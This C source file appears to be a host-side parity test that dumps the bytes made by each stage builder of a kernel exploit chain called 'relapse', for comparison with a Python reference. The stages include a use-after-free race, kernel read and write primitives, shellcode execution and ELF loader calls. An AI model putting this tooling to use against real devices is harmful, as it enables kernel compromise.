/* Host parity dumper for the relapse ROP stages: emit the exact bytes each
 * bp_stage_* builder produces, for each relapse firmware named on argv, as
 * "<fw> <stage> <hex>" lines. Compared against ref_stages.py by parity_stages.py.
 *
 * Build (host): cc -I../components/blupoint dump_stages.c \
 *     ../components/blupoint/bp_*.c -o dump_stages
 */
#include <stdio.h>
#include "bp_fw.h"
#include "bp_relapse_stages.h"

#define TEST_N  0x801000000ULL
#define TEST_LC 0x810000000ULL
#define TEST_LK 0x820000000ULL
#define TEST_KB 0xFFFFFFFF80000000ULL

static void emit(const char *fw, const char *name, const uint8_t *p, size_t n) {
    printf("%s %s ", fw, name);
    for (size_t i = 0; i < n; i++) printf("%02x", p[i]);
    printf("\n");
}

/* One stage call: fresh bp_rop, build, emit, free. */
#define DUMP(name, call) do {                                   \
    bp_rop r; size_t len;                                       \
    const uint8_t *p = call;                                    \
    emit(fw, name, p, len);                                     \
    bp_rop_free(&r);                                            \
} while (0)

static void dump_fw(const char *fw) {
    bp_fw_t f;
    if (bp_fw_bind(&f, fw) != 0) { fprintf(stderr, "bind fail %s\n", fw); return; }
    if (!f.rp) { fprintf(stderr, "no relapse offsets %s\n", fw); return; }

    bp_sctx c;
    if (bp_sctx_init(&c, &f, TEST_N, TEST_LC, TEST_LK, TEST_KB, 1) != 0) {
        fprintf(stderr, "sctx init fail %s\n", fw); return;
    }
    uint64_t S = c.SCRATCH, KB = c.kbase;

    static const uint8_t ids3[12] = {1,0,0,0, 2,0,0,0, 3,0,0,0};
    static const uint8_t grp2[8]  = {0x11,0,0,0, 0x22,0,0,0};
    static const int32_t fds3[3]  = {4,5,6};
    uint64_t kr_addrs[2]  = { KB + 0x100, KB + 0x108 };
    uint64_t kw_addrs[2]  = { KB + 0x100, KB + 0x108 };
    uint32_t kw_vals[2]   = { 1, 2 };

    DUMP("relocate_workarea", bp_stage_relocate_workarea(&c, &r, 0x20000, &len));
    DUMP("copy_conn_fd",      bp_stage_copy_conn_fd(&c, &r, S + 0x40, &len));
    DUMP("aio_cleanup",       bp_stage_aio_cleanup(&c, &r, ids3, 3, &len));
    DUMP("close_fds",         bp_stage_close_fds(&c, &r, fds3, 3, &len));
    DUMP("get_affinity",      bp_stage_get_affinity(&c, &r, &len));
    DUMP("park_workers_0",    bp_stage_park_workers(&c, &r, 0, 4, &len));
    DUMP("park_workers_1",    bp_stage_park_workers(&c, &r, 1, 4, &len));
    DUMP("setup_batch_0",     bp_stage_setup_batch(&c, &r, 0, 4, &len));
    DUMP("setup_batch_1",     bp_stage_setup_batch(&c, &r, 1, 4, &len));
    DUMP("race_load",         bp_stage_race_load(&c, &r, grp2, 2, 0x1000, 0x2000, &len));
    DUMP("race_fire_full",    bp_stage_race_fire(&c, &r, 2, 0, &len));
    DUMP("race_fire_uaf",     bp_stage_race_fire(&c, &r, 2, 1, &len));
    DUMP("name_to_mib",       bp_stage_name_to_mib(&c, &r, "kern.smp.cpus", &len));
    DUMP("write_test",        bp_stage_write_test(&c, &r, "kern.smp.cpus", 0x41414141, &len));
    DUMP("cancel_read",       bp_stage_cancel_read(&c, &r, grp2, 1, "kern.smp.cpus", &len));
    DUMP("cancel_and_test",   bp_stage_cancel_and_test(&c, &r, grp2, 1, "kern.smp.cpus", 0x41414141, &len));
    DUMP("kread_batch",       bp_stage_kread_batch(&c, &r, kr_addrs, 2, &len));
    DUMP("kwrite32",          bp_stage_kwrite32(&c, &r, KB + 0x100, 0xDEADBEEF, &len));
    DUMP("kwrite32_batch",    bp_stage_kwrite32_batch(&c, &r, kw_addrs, kw_vals, 2, &len));
    DUMP("kwrite32_oidc",     bp_stage_kwrite32_oidc(&c, &r, 0x1234, &len));
    DUMP("jitshm_create",     bp_stage_jitshm_create(&c, &r, 0x4000, &len));
    DUMP("mmap_fd",           bp_stage_mmap_fd(&c, &r, 0x4000, 5, 7, 1, &len));
    DUMP("recv_into",         bp_stage_recv_into(&c, &r, S + 0x5000, 0x1000, &len));
    DUMP("socket_ipv6_pair",  bp_stage_socket_ipv6_pair(&c, &r, &len));
    DUMP("setsockopt_ipv6",   bp_stage_setsockopt_ipv6(&c, &r, 5, 6, &len));
    DUMP("create_single_pipe", bp_stage_create_single_pipe(&c, &r, &len));
    DUMP("call_elfldr",       bp_stage_call_elfldr(&c, &r, KB + 0x5000, 4, 5, 6, 7,
                                                   0xAAAA, 0xBBBB, 0, &len));
    DUMP("call_shellcode",    bp_stage_call_shellcode(&c, &r, S + 0x6000, S + 0x7000,
                                                      0x30, 0x30, 0, &len));
    DUMP("kexp_spawn",        bp_stage_kexp_spawn(&c, &r, KB + 0x5000, 4, 5, 6, 7,
                                                  KB + 0x9000, S + 0x8000, 0x1000, &len));
    DUMP("kexp_join",         bp_stage_kexp_join(&c, &r, 0x1234, &len));
    DUMP("done_exit",         bp_stage_done(&c, &r, "RELAPSE DONE", 0, &len));
    DUMP("done_halt",         bp_stage_done(&c, &r, "RELAPSE DONE", 1, &len));
    DUMP("diag_ping",         bp_stage_diag(&c, &r, "ping", &len));
    DUMP("diag_socketpair",   bp_stage_diag(&c, &r, "socketpair", &len));
    DUMP("diag_aio_submit",   bp_stage_diag(&c, &r, "aio_submit", &len));
    DUMP("diag_aio_poll",     bp_stage_diag(&c, &r, "aio_poll", &len));
    DUMP("diag_setup_mini",   bp_stage_diag(&c, &r, "setup_mini", &len));
    DUMP("diag_getpid",       bp_stage_diag(&c, &r, "getpid", &len));
}

int main(int argc, char **argv) {
    for (int i = 1; i < argc; i++) dump_fw(argv[i]);
    return 0;
}
